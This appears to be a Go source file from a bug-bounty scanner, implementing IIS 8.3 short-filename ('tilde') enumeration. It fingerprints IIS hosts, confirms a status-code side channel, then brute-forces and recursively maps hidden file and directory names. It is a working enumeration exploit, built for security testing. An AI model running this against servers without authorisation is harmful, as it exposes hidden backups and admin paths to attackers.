// Package tildeenum implements the classic "IIS tilde enumeration"
// technique (also called 8.3 short-filename disclosure): on an IIS
// server that still generates legacy DOS-compatible 8.3 short names
// for its files/directories (WEBCON~1.CON for web.config, and so on),
// a request whose path contains a wildcard short-name pattern like
// "*~1*" gets parsed differently by the IIS/ASP.NET request pipeline
// depending on whether that pattern matches a REAL short name on
// disk -- letting an attacker recover real (possibly hidden/backup/
// old-admin-panel) file and directory names character-by-character
// via nothing but a repeatable HTTP status-code side channel, without
// ever actually reading the target file's content.
//
// This package is gated -- see LooksLikeIIS -- to only ever run
// against a host bbtool has already fingerprinted as IIS/ASP.NET
// (Server header, X-Aspnet-Version/X-Powered-By headers, or
// webanalyze's own Wappalyzer-database match), never blindly probed
// against every host in a scan.
//
// Zero-false-positive design (this technique has a well-documented
// history of naive implementations misfiring -- see the notes below):
//
//  1. There is NO universal fixed status-code pair. Folklore says
//     "400 = match, 404 = no match", but the actual codes vary by
//     server/config -- some hardened setups use 404 vs 500, others
//     something else entirely. confirm() never assumes a code; it
//     empirically discovers whatever TWO DIFFERENT, INDIVIDUALLY
//     STABLE codes this specific server actually returns for a
//     guaranteed-no-match pattern ("*~9*" -- Windows essentially
//     never reaches a 9th same-stem collision) versus a
//     virtually-guaranteed-match pattern ("*~1*"), repeating each
//     probe stabilityReps times and refusing to trust a single
//     one-shot response (the same "no single unverified baseline"
//     discipline as this project's own timing-based SQLi/command-
//     injection checks).
//  2. If the two never differ (or either is unstable -- a WAF/rate
//     limiter, a soft-404 page, or simply a patched/hardened server),
//     Scan reports NOTHING. This also correctly covers the single
//     biggest modern false-positive trap: since Windows Server 2008
//     R2, 8.3 short-name generation is DISABLED BY DEFAULT on new
//     volumes (see `fsutil 8dot3name query`) -- a fully patched,
//     modern IIS box can legitimately show no differential at all
//     even though the request-parsing "feature" itself still exists,
//     and that must be reported as "not vulnerable", not a finding.
//  3. Character-by-character enumeration re-confirms every candidate
//     TWICE (resolveChars) before accepting it, guarding against a
//     rare transient response coincidentally matching the confirmed
//     "match" status and silently steering enumeration down a wrong
//     branch.
//  4. Every finding this package returns is built entirely from the
//     server's own real, reproduced status-code behavior -- it never
//     guesses or fabricates a filename, and a webroot where the
//     differential is confirmed but no name could be resolved within
//     the request budget is reported as a lower-confidence,
//     structural-only finding, never a fabricated "found: X".
//
// Sources cross-referenced while implementing this (this is a well-
// documented, decade-old technique, not something to reinvent from
// guesswork): Soroush Dalili's original research and the
// bitquark/shortscan tool (the modern reference implementation this
// package's confirm/enumerate algorithm follows most closely),
// Rapid7's metasploit-framework auxiliary/scanner/http/
// iis_shortname_scanner module, and PT Security's public write-up of
// the technique.
package tildeenum

import (
	"context"
	"crypto/rand"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"strconv"
	"strings"
	"time"

	"bbtool/internal/httpcheck"
	"bbtool/internal/modules/xssverify"
	"bbtool/internal/ratelimit"
	"bbtool/internal/rawreq"
)

const (
	SeverityLow    = "low"
	SeverityMedium = "medium"
)

// Finding is one observation from this package.
type Finding struct {
	Title       string
	Severity    string
	Description string
	Evidence    string
	URL         string
	Exploited   bool
	RawRequest  string
	// Screenshot is a best-effort PNG proof-of-finding -- see the
	// per-Finding construction sites below for what URL gets shot.
	Screenshot []byte
}

// LooksLikeIIS reports whether a probed host is worth spending any
// tilde-enumeration requests on at all -- this technique is IIS/
// ASP.NET-specific and structurally meaningless against anything
// else, so gating on a real fingerprint signal (rather than trying it
// against every host) is both cheaper and avoids the ambiguous-
// response noise a non-IIS server's own routing could otherwise
// produce. Any ONE of these signals is treated as sufficient --
// they're independent, corroborating sources, the same OR-across-
// signals discipline hostIsWordPress (scan.go) already uses for its
// own tech gate.
func LooksLikeIIS(server string, headers map[string]string, tech []string) bool {
	s := strings.ToLower(server)
	if strings.Contains(s, "microsoft-iis") || strings.Contains(s, "iis/") {
		return true
	}
	if headers != nil {
		if headers["X-Aspnet-Version"] != "" {
			return true
		}
		if strings.Contains(strings.ToLower(headers["X-Powered-By"]), "asp.net") {
			return true
		}
	}
	for _, t := range tech {
		if t == "IIS" || t == "Microsoft ASP.NET" || t == "ASP.NET Boilerplate" {
			return true
		}
	}
	return false
}

// triggerExtensions are candidate extensions appended after the magic
// tilde segment as a SEPARATE trailing path segment (e.g.
// "/*~1*/bbtool-tilde-probe.aspx") purely so a registered ISAPI/
// ASP.NET handler actually parses the preceding path -- a plain
// static-file request never reliably shows the differential, since
// it's IIS's own request-validation/routing layer (not the static
// file handler) that does the tilde-aware short-name matching this
// technique abuses. The trailing file itself never needs to exist.
var triggerExtensions = []string{".aspx", ".asp", ".cer"}

// probeMethods: try GET first (works on the overwhelming majority of
// real targets); OPTIONS as a fallback for the rare hardened setup
// that only exposes the differential on a non-GET verb.
var probeMethods = []string{http.MethodGet, http.MethodOptions}

// charset is every character Windows permits in an 8.3 short name,
// case-insensitively (short-name comparison is case-insensitive, so
// upper-case alone is enough) -- letters, digits, and the documented
// symbol set, cross-checked against bitquark/shortscan's own charset.
const charset = "ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789-_()&'!#$%@^{}~"

const (
	maxNameLen        = 6    // Windows' own 8.3 name-part hard limit
	maxExtLen         = 3    // Windows' own 8.3 extension-part hard limit
	maxCounter        = 2    // how many same-stem collisions ("~1", "~2", ...) to probe for per directory
	stabilityReps     = 4    // repeats required to trust a baseline status code
	maxRecursionDepth = 3    // safety valve on how deep a discovered-directory chain gets re-enumerated
	maxTotalRequests  = 1200 // safety valve, not a feature cap -- see this package's own doc comment
)

// confirmedConfig is the server-specific probe recipe Scan discovers
// once per host and reuses for every subsequent probe: which trigger
// extension/HTTP method reproduces a differential, and what the two
// stable status codes actually are on THIS server.
type confirmedConfig struct {
	ext       string
	method    string
	posStatus int
	negStatus int
}

type resolvedEntry struct {
	name  string // full resolved short name, e.g. "REPORT~1.TXT"
	path  string // full path from webroot, e.g. "/backup/REPORT~1.TXT"
	isDir bool
}

type scanner struct {
	ctx      context.Context
	client   *http.Client
	scheme   string
	host     string
	requests int
}

func (s *scanner) budget() int { return maxTotalRequests - s.requests }

// buildURL assembles the exact magic probe URL for one directory --
// built via a url.URL struct literal (never string-concatenated then
// re-parsed) so Go's own path escaper correctly percent-encodes any
// charset symbol that would otherwise be ambiguous in a URL (#, %),
// while leaving the technique's actual magic characters (~ and *)
// unescaped, exactly as a real browser/client would send them --
// IIS decodes percent-encoding before its own short-name matching
// either way, so this is never a fidelity concern for the technique
// itself.
func (s *scanner) buildURL(dirPath, segment, triggerExt string) string {
	u := &url.URL{Scheme: s.scheme, Host: s.host, Path: dirPath + segment + "/bbtool-tilde-probe" + triggerExt}
	return u.String()
}

func (s *scanner) do(method, rawURL string) (status int, raw string, err error) {
	req, err := http.NewRequestWithContext(s.ctx, method, rawURL, nil)
	if err != nil {
		return 0, "", err
	}
	req.Header.Set("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36")
	raw = rawreq.Capture(req)
	resp, err := s.client.Do(req)
	if err != nil {
		return 0, "", err
	}
	defer resp.Body.Close()
	_, _ = io.Copy(io.Discard, io.LimitReader(resp.Body, 4096))
	return resp.StatusCode, raw, nil
}

// repeatStable sends n requests and returns the shared status code
// only if every single one of them agrees -- a single divergent
// response (rate limiting, a flaky backend, a randomized challenge
// page) makes the whole baseline untrustworthy, so ok is false rather
// than silently returning a possibly-wrong majority code.
func (s *scanner) repeatStable(method, rawURL string, n int) (status int, raw string, ok bool) {
	for i := 0; i < n; i++ {
		if s.ctx.Err() != nil {
			return 0, "", false
		}
		st, r, err := s.do(method, rawURL)
		s.requests++
		if err != nil {
			return 0, "", false
		}
		if i == 0 {
			status, raw = st, r
		} else if st != status {
			return 0, "", false
		}
	}
	return status, raw, true
}

// randomStem returns a fresh, virtually-impossible-to-collide 6-
// character stem drawn from the same charset real short names use --
// long/random enough that no real file's own stem could plausibly
// equal it by chance, used by confirm's own artifact check below.
//
// Letters only, deliberately NOT the full short-name charset: that
// charset contains '~' and digits, so a random stem could itself read
// as a counter ("XQ~4AB~1*") -- the probe then no longer asks "does a
// name with THIS stem exist under counter 1", the artifact check
// passed by accident (~12% of stems), and a pattern-shape artifact was
// enumerated as dozens of fake AAAAAA~1-style names.
func randomStem() string {
	const letters = "ABCDEFGHIJKLMNOPQRSTUVWXYZ"
	b := make([]byte, maxNameLen)
	_, _ = rand.Read(b)
	out := make([]byte, maxNameLen)
	for i, v := range b {
		out[i] = letters[int(v)%len(letters)]
	}
	return string(out)
}

// artifactChecks is how many independent random stems must all get the
// no-match status before a differential is trusted.
const artifactChecks = 3

// looksLikeRealDifferential guards against a false-positive class found
// LIVE (2026-10-05, dotsquares.com's own hosts, including a genuine
// Microsoft-IIS/10.0 one -- this is NOT an IIS-vs-other-platform
// problem): the bare wildcard probes "*~1*"/"*~9*" can come back
// stable AND mutually different for reasons that have NOTHING to do
// with any real short name existing -- some request-validation/
// routing layer reacting to the WILDCARD PATTERN SHAPE itself (an
// empty/short stem combined with one specific counter digit), not to
// whatever actual files are on disk. Caught by probing the EXACT SAME
// counter with a freshly-random, essentially-guaranteed-not-to-collide
// SPECIFIC stem instead of "*": a genuine short-name differential MUST
// treat that as a clean no-match (the same status as the "*~9*"
// control), because no real 8.3 name can equal a random 6-character
// string chosen fresh for this one check. If it instead reproduces the
// "match" status, the server's differential is driven by the pattern's
// shape, not by real content, and this (method, ext) combination must
// not be trusted.
func (s *scanner) looksLikeRealDifferential(dirPath, ext, method string, negStatus int) bool {
	for i := 0; i < artifactChecks; i++ {
		cURL := s.buildURL(dirPath, randomStem()+"~1*", ext)
		cStatus, _, ok := s.repeatStable(method, cURL, stabilityReps)
		if !ok || cStatus != negStatus {
			return false
		}
	}
	return true
}

// confirm empirically discovers this specific server's own match/no-
// match status-code pair at dirPath (see this package's own doc
// comment, point 1) -- trying every (method, trigger extension)
// combination in turn and returning the first one that produces two
// individually stable, mutually different codes AND passes
// looksLikeRealDifferential's own artifact check. Returns nil (no
// finding at all) if none does.
func (s *scanner) confirm(dirPath string) (cfg *confirmedConfig, negURL, posURL, negRaw, posRaw string) {
	for _, method := range probeMethods {
		for _, ext := range triggerExtensions {
			if s.budget() <= 0 {
				return nil, "", "", "", ""
			}
			nURL := s.buildURL(dirPath, "*~9*", ext)
			nStatus, nRaw, ok := s.repeatStable(method, nURL, stabilityReps)
			if !ok {
				continue
			}
			pURL := s.buildURL(dirPath, "*~1*", ext)
			pStatus, pRaw, ok := s.repeatStable(method, pURL, stabilityReps)
			if !ok {
				continue
			}
			if pStatus == nStatus {
				continue
			}
			if !s.looksLikeRealDifferential(dirPath, ext, method, nStatus) {
				continue
			}
			return &confirmedConfig{ext: ext, method: method, posStatus: pStatus, negStatus: nStatus}, nURL, pURL, nRaw, pRaw
		}
	}
	return nil, "", "", "", ""
}

// probeMatches sends ONE request for segment and reports whether it
// reproduced cfg's confirmed "match" status. Used during enumeration
// (not confirm itself), where re-baselining every single character
// guess would multiply the request cost by stabilityReps for no real
// benefit once the server's own differential behavior is already
// established -- callers that accept a match (resolveChars) still
// re-check once before committing to it, see below.
func (s *scanner) probeMatches(dirPath, segment string, cfg confirmedConfig) bool {
	u := s.buildURL(dirPath, segment, cfg.ext)
	st, _, err := s.do(cfg.method, u)
	s.requests++
	return err == nil && st == cfg.posStatus
}

// resolveNames returns every complete name-part string this package
// can resolve for the given collision counter at dirPath, exploring
// EVERY charset branch that extends a still-viable prefix -- not just
// the first one found. This matters because a short name's counter is
// assigned per DISTINCT 6-character stem, independently: two entirely
// unrelated long names in the same directory (e.g. "ProductCatalog
// Service.aspx" and "AdministratorBackupOld.zip") routinely BOTH get
// counter 1, since neither's own truncated stem collides with the
// other's. A naive "keep only the first matching character at each
// position" greedy search would silently stop after finding whichever
// one happens to come first in charset order and never discover its
// siblings -- caught live by this package's own test suite
// (TestScan_ResolvesFileAndRecursesIntoDirectory originally missed a
// second root-level entry until this was fixed to branch properly).
// Each successful charset match is re-confirmed once more before the
// branch is followed, guarding against a rare transient fluke.
func (s *scanner) resolveNames(dirPath string, counter int, cfg confirmedConfig) []string {
	var out []string
	var explore func(prefix string)
	explore = func(prefix string) {
		if s.budget() <= 0 {
			return
		}
		if len(prefix) >= maxNameLen {
			out = append(out, prefix)
			return
		}
		extended := false
		for _, c := range charset {
			if s.budget() <= 0 {
				break
			}
			cand := prefix + string(c)
			segment := cand + fmt.Sprintf("*~%d*", counter)
			if !s.probeMatches(dirPath, segment, cfg) {
				continue
			}
			if !s.probeMatches(dirPath, segment, cfg) {
				continue // didn't reproduce on the confirming re-check -- treat as a fluke, not a real match
			}
			extended = true
			explore(cand)
		}
		if !extended && prefix != "" {
			out = append(out, prefix) // no charset rune extends this prefix further -- it's a complete, real short-name stem
		}
	}
	explore("")
	return out
}

// resolveExt brute-forces the (uniquely determined -- unlike the name
// part above, a fixed name+counter pair identifies exactly one real
// entry, so no branching is needed here) extension characters for one
// already-resolved name+counter, the same greedy "first match wins,
// double-confirmed" search resolveNames itself used to use before it
// needed branching.
func (s *scanner) resolveExt(dirPath, name string, counter int, cfg confirmedConfig) string {
	value := ""
	for len(value) < maxExtLen {
		if s.budget() <= 0 {
			return value
		}
		matched := ""
		for _, c := range charset {
			if s.budget() <= 0 {
				break
			}
			cand := value + string(c)
			segment := fmt.Sprintf("%s~%d.%s*", name, counter, cand)
			if !s.probeMatches(dirPath, segment, cfg) {
				continue
			}
			if !s.probeMatches(dirPath, segment, cfg) {
				continue
			}
			matched = cand
			break
		}
		if matched == "" {
			break
		}
		value = matched
	}
	return value
}

// classify sends a direct (no wildcard) request for the fully-
// resolved short name and reports whether it looks like a directory --
// a 3xx redirect whose Location ends in "/" is IIS's own standard
// "this is a directory, redirecting to its canonical trailing-slash
// form" behavior, the same signal webenum/authcrawl already rely on
// elsewhere in this project for directory detection.
func (s *scanner) classify(dirPath, shortName string) bool {
	full := s.scheme + "://" + s.host + dirPath + shortName
	req, err := http.NewRequestWithContext(s.ctx, http.MethodGet, full, nil)
	if err != nil {
		return false
	}
	resp, err := s.client.Do(req)
	if err != nil {
		return false
	}
	defer func() {
		_, _ = io.Copy(io.Discard, io.LimitReader(resp.Body, 4096))
		resp.Body.Close()
	}()
	s.requests++
	if resp.StatusCode < 300 || resp.StatusCode >= 400 {
		return false
	}
	loc := strings.SplitN(resp.Header.Get("Location"), "?", 2)[0]
	loc = strings.SplitN(loc, "#", 2)[0]
	return strings.HasSuffix(loc, "/")
}

// enumerateDir resolves every short name it can find directly inside
// dirPath (trying same-stem collision counters 1..maxCounter, and at
// each counter every distinct stem resolveNames finds -- a directory
// routinely holds several files/directories that all independently
// land on the same counter), then recurses into any resolved
// directory up to maxRecursionDepth -- all of it bounded by the
// shared per-host request safety valve, so a directory with unusually
// many entries degrades to a partial (not wrong, not crashing) result
// rather than an unbounded scan.
func (s *scanner) enumerateDir(dirPath string, cfg confirmedConfig, depth int) []resolvedEntry {
	if depth > maxRecursionDepth {
		return nil
	}
	var out []resolvedEntry
	for counter := 1; counter <= maxCounter; counter++ {
		if s.budget() <= 0 {
			break
		}
		names := s.resolveNames(dirPath, counter, cfg)
		if len(names) == 0 {
			break // no entry at this collision counter -- Windows assigns counters sequentially, so nothing higher exists either
		}
		for _, name := range names {
			ext := s.resolveExt(dirPath, name, counter, cfg)
			short := name + "~" + strconv.Itoa(counter)
			if ext != "" {
				short += "." + ext
			}
			isDir := s.classify(dirPath, short)
			out = append(out, resolvedEntry{name: short, path: dirPath + short, isDir: isDir})
			if isDir {
				out = append(out, s.enumerateDir(dirPath+short+"/", cfg, depth+1)...)
			}
		}
	}
	return out
}

// Scan checks targetURL's host for IIS tilde/8.3 short-filename
// enumeration and, if confirmed, brute-forces every short name it can
// resolve within its request budget starting at the webroot.
//
// base is the caller's own HTTP client -- only its Transport (proxy/
// TLS settings) is reused, via a freshly built client with redirect-
// following disabled (status-code comparison must see the raw
// response a redirect would otherwise mask), so this never mutates or
// otherwise affects the caller's own client.
//
// verifier (nil-safe) is xssverify's shared headless-browser instance,
// reused here purely for its already-exported, general-purpose
// Screenshot(ctx, url) method -- this package has no browser
// dependency of its own beyond that one call, and every Exploited:true
// finding gets a screenshot, matching this project's existing
// unconditional screenshot policy.
func Scan(ctx context.Context, base *http.Client, targetURL string, verifier *xssverify.Verifier, onEvent func(string)) []Finding {
	u, err := url.Parse(targetURL)
	if err != nil || u.Host == "" || (u.Scheme != "http" && u.Scheme != "https") {
		return nil
	}
	log := func(msg string) {
		if onEvent != nil {
			onEvent(msg)
		}
	}

	var transport http.RoundTripper
	if base != nil {
		// base came from an already-rate-limited scan client, so its
		// Transport is already wrapped -- reuse it as-is (wrapping it again
		// would make every request wait on the limiter twice, halving the
		// effective rate).
		transport = base.Transport
	} else {
		// No base client to inherit from: build a limiter-wrapped transport
		// so this path still honors the scan-wide request-rate cap (no-op
		// when no cap is set). See internal/ratelimit.
		transport = ratelimit.WrapTransport(ctx, nil)
	}
	client := &http.Client{
		Timeout:       15 * time.Second,
		Transport:     transport,
		CheckRedirect: func(req *http.Request, via []*http.Request) error { return http.ErrUseLastResponse },
	}
	s := &scanner{ctx: ctx, client: client, scheme: u.Scheme, host: u.Host}

	log("tildeenum: " + u.Host + ": checking for IIS/ASP.NET short-filename (tilde) enumeration")
	cfg, negURL, posURL, _, posRaw := s.confirm("/")
	if cfg == nil {
		log("tildeenum: " + u.Host + ": no stable tilde-parsing differential found -- not vulnerable (patched/normalized), 8.3 short-name generation disabled on this server, or no short-named entries exist at the webroot")
		return nil
	}

	// Independent corroboration baseline -- a genuine random-
	// nonexistent path, fetched once per host, completely outside the
	// wildcard/tilde side channel. Found live (2026-10-05,
	// dotsquares.com): every resolved short name, fetched DIRECTLY (no
	// wildcard at all), came back byte-for-byte indistinguishable from
	// this exact baseline on every host tested, including a genuine
	// Microsoft-IIS/10.0 one -- yet a real static asset on the SAME
	// host (favicon.ico) came back clearly different (a real 200 with
	// real content), proving this comparison DOES discriminate real
	// content from non-existence here, it just never actually got
	// applied to tildeenum's own resolved names before this fix. A
	// wildcard differential can be real and reproducible while the
	// specific name it resolves to still can't be independently
	// confirmed to exist (it may genuinely not exist, or exist but sit
	// entirely behind an auth wall/rewrite that makes it
	// indistinguishable from nothing) -- see the per-entry check below
	// for how this downgrades such a finding instead of either hiding
	// it or overclaiming it.
	baseline := httpcheck.FetchBaseline(ctx, client, u.Scheme+"://"+u.Host)
	log(fmt.Sprintf("tildeenum: %s: confirmed -- a wildcard '~1' short-name pattern reproducibly returns HTTP %d while an unmatched '~9' pattern reproducibly returns HTTP %d (method=%s, trigger=%s)",
		u.Host, cfg.posStatus, cfg.negStatus, cfg.method, cfg.ext))

	entries := s.enumerateDir("/", *cfg, 0)

	if len(entries) == 0 {
		f := Finding{
			Title:     "IIS/ASP.NET short filename (8.3/'tilde') disclosure confirmed",
			Severity:  SeverityLow,
			Exploited: true,
			Description: fmt.Sprintf(
				"This IIS/ASP.NET server reproducibly responds differently to a wildcard short-filename ('~1') "+
					"pattern than to one that cannot match ('~9'): repeated requests to %s consistently return "+
					"HTTP %d, while repeated requests to %s consistently return HTTP %d. This confirms legacy 8.3 "+
					"short-filename generation is enabled and its tilde-parsing side channel can be used to "+
					"enumerate real file/directory names character-by-character (the classic 'IIS tilde "+
					"enumeration' technique) -- bbtool's own charset-based brute force did not resolve a complete "+
					"short name at the webroot within its request budget, but the underlying disclosure primitive "+
					"itself is confirmed and reproducible.",
				posURL, cfg.posStatus, negURL, cfg.negStatus),
			Evidence:   fmt.Sprintf("%s %s -> HTTP %d (repeated %dx)\n%s %s -> HTTP %d (repeated %dx, no match)", cfg.method, posURL, cfg.posStatus, stabilityReps, cfg.method, negURL, cfg.negStatus, stabilityReps),
			URL:        u.Scheme + "://" + u.Host + "/",
			RawRequest: posRaw,
		}
		if verifier != nil {
			f.Screenshot = verifier.Screenshot(ctx, posURL)
		}
		return []Finding{f}
	}

	out := make([]Finding, 0, len(entries))
	for _, e := range entries {
		kind := "file"
		if e.isDir {
			kind = "directory"
		}
		fullURL := u.Scheme + "://" + u.Host + e.path
		log(fmt.Sprintf("tildeenum: %s: resolved short name %s (%s) at %s", u.Host, e.name, kind, e.path))

		// Independent corroboration: does fetching this resolved name
		// DIRECTLY (no wildcard, no side channel at all) look like
		// anything other than the exact same genuine-nonexistent-path
		// baseline captured above? See this baseline's own doc comment
		// for the live incident this guards against.
		s.requests++
		status, length, body, directRaw := httpcheck.FetchPath(ctx, s.client, fullURL)
		// ResemblesBaseline's own tolerance band (10%+16 bytes) is a
		// deliberately generous match for typical page sizes, but that
		// "+16" floor means it calls ANY two short bodies (a handful of
		// bytes each, common for tiny JSON/text responses) "the same"
		// even when their actual status codes differ -- a status-code
		// difference is never ambiguous the way body length can be, so
		// it's checked explicitly rather than trusted to the length/
		// content heuristic alone.
		corroborated := status != 0 && (status != baseline.Status || !httpcheck.ResemblesBaseline(length, body, baseline))

		var f Finding
		if corroborated {
			f = Finding{
				Title:     "IIS/ASP.NET short filename (8.3/'tilde') disclosure: " + e.name,
				Severity:  SeverityMedium,
				Exploited: true,
				Description: fmt.Sprintf(
					"bbtool confirmed this IIS/ASP.NET server's legacy 8.3 short-filename generation is enabled and "+
						"used its tilde-parsing status-code side channel (character-by-character wildcard brute force -- "+
						"no request ever read the real target file's content) to recover the real Windows short name "+
						"of a %s at this path: %s, AND independently confirmed it by fetching that exact path directly: "+
						"it responds differently from a genuine random-nonexistent-path baseline (not just via the "+
						"wildcard side channel). Short names truncate to 6 characters plus a 3-character extension, "+
						"so this may be a truncated prefix of a longer real name -- it still discloses otherwise-hidden "+
						"file/directory naming (old/renamed admin panels, backup or config files, ...) that can "+
						"materially narrow further attacks.",
					kind, fullURL),
				Evidence: fmt.Sprintf("Resolved short name: %s\nFull path: %s\nKind: %s\nDirect fetch: HTTP %d, %d bytes -- distinct from the baseline (HTTP %d, %d bytes)",
					e.name, e.path, kind, status, length, baseline.Status, len(baseline.Body)),
				URL:        fullURL,
				RawRequest: directRaw,
			}
		} else {
			// The wildcard differential is real and reproducible (it
			// passed confirm's own artifact check), but this specific
			// resolved name can't be told apart from a path that simply
			// doesn't exist when fetched directly -- it may genuinely
			// not exist (the technique found a real differential but
			// this particular character-by-character resolution still
			// drifted/guessed wrong), or it may exist behind an
			// auth-wall/rewrite that makes every path look the same.
			// Either way, reporting this as a confirmed disclosure that
			// "materially narrows further attacks" would be an
			// overclaim no second signal backs up -- reported honestly,
			// at low confidence, instead.
			f = Finding{
				Title:    "IIS/ASP.NET short filename (8.3/'tilde') wildcard match (unconfirmed): " + e.name,
				Severity: SeverityLow,
				Description: fmt.Sprintf(
					"This IIS/ASP.NET server's tilde-parsing wildcard side channel resolved a short name, %s, for a "+
						"%s at %s -- but fetching that exact path directly responds identically to a genuine random-"+
						"nonexistent-path baseline on this host (same status, same body). This does not disprove the "+
						"wildcard differential itself (confirmed reproducible and validated against a pattern-shape "+
						"artifact check), but this specific resolved name could not be independently corroborated: it "+
						"may not actually exist, or may exist entirely behind an auth wall/rewrite indistinguishable "+
						"from nothing. Reported at low confidence rather than as a confirmed disclosure.",
					e.name, kind, fullURL),
				Evidence: fmt.Sprintf("Resolved short name: %s\nFull path: %s\nKind: %s\nDirect fetch: HTTP %d, %d bytes -- indistinguishable from the baseline (HTTP %d, %d bytes)",
					e.name, e.path, kind, status, length, baseline.Status, len(baseline.Body)),
				URL:        fullURL,
				RawRequest: directRaw,
			}
		}
		if verifier != nil && corroborated {
			f.Screenshot = verifier.Screenshot(ctx, fullURL)
		}
		out = append(out, f)
	}
	return out
}
